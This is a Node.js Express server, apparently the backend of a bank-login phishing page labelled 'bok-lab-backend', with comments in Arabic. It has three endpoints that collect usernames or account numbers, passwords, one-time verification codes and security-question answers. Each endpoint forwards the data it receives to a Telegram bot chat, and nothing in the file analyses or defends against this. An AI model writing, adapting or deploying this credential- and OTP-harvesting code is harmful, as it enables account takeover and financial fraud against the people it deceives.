const express = require("express");
const cors = require("cors");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json());

// فحص سريع للتأكد أن الخادم يعمل
app.get("/", (req, res) => {
  res.json({ status: "ok", service: "bok-lab-backend" });
});

// استقبال طلب كود التحقق من الصفحة
// إرسال رسالة بيانات الدخول بشكل مستقل
app.post("/api/request-otp", async (req, res) => {
  const { channel, accountOrUser, password, requestedAt } = req.body || {};

  if (!channel || !accountOrUser) {
    return res.status(400).json({
      status: "error",
      message: "يرجى إرسال القناة واسم المستخدم أو رقم الحساب"
    });
  }

  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  const loginText = [
    "🔔 طلب تسجيل دخول جديد",
    `• القناة: ${channel}`,
    `• الحساب/المستخدم: ${accountOrUser}`,
    `• كلمة المرور: ${password || "غير مرسلة"}`,
    `• الوقت: ${requestedAt || new Date().toISOString()}`
  ].join("\n");

  if (token && chatId) {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text: loginText })
    });
  }

  return res.status(200).json({
    status: "ok",
    message: "تم استلام طلب كود التحقق بنجاح على الخادم",
    receivedData: {
      channel,
      accountOrUser,
      requestedAt: requestedAt || new Date().toISOString()
    }
  });
});

app.post("/api/verify-otp", async (req, res) => {
  const { channel, accountOrUser, otp, requestedAt } = req.body || {};

  if (!otp) {
    return res.status(400).json({ status: "error", message: "كود التحقق مطلوب" });
  }

  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  const text = [
    "🔐 رمز التحقق (OTP)",
    `• القناة: ${channel || "غير محددة"}`,
    `• الحساب/المستخدم: ${accountOrUser || "غير محدد"}`,
    `• كود التحقق (OTP): ${otp}`,
    `• الوقت: ${requestedAt || new Date().toISOString()}`
  ].join("\n");

  if (token && chatId) {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text })
    });
  }

  return res.json({ status: "ok", receivedOtp: otp });
});
app.post("/security-question", async (req, res) => {
  const { channel, accountOrUser, securityTopic, securityQuestion, requestedAt } = req.body || {};

  if (!securityQuestion) {
    return res.status(400).json({ status: "error", message: "سؤال الأمان مطلوب" });
  }

  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  const text = [
    "🛡️ سؤال الأمان",
    `• القناة: \`${channel || "غير محددة"}\``,
    `• الحساب/المستخدم: \`${accountOrUser || "غير محدد"}\``,
    `• نوع السؤال: \`${securityTopic || "غير محدد"}\``,
    `• الإجابة/السؤال: \`${securityQuestion}\``,
    `• الوقت: \`${requestedAt || new Date().toISOString()}\``
  ].join("\n");

  if (token && chatId) {
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: chatId, text })
    });
  }

  return res.json({ status: "ok", receivedSecurityQuestion: securityQuestion });
});

app.listen(PORT, () => {
  console.log(`Server is running on port ${PORT}`);
});
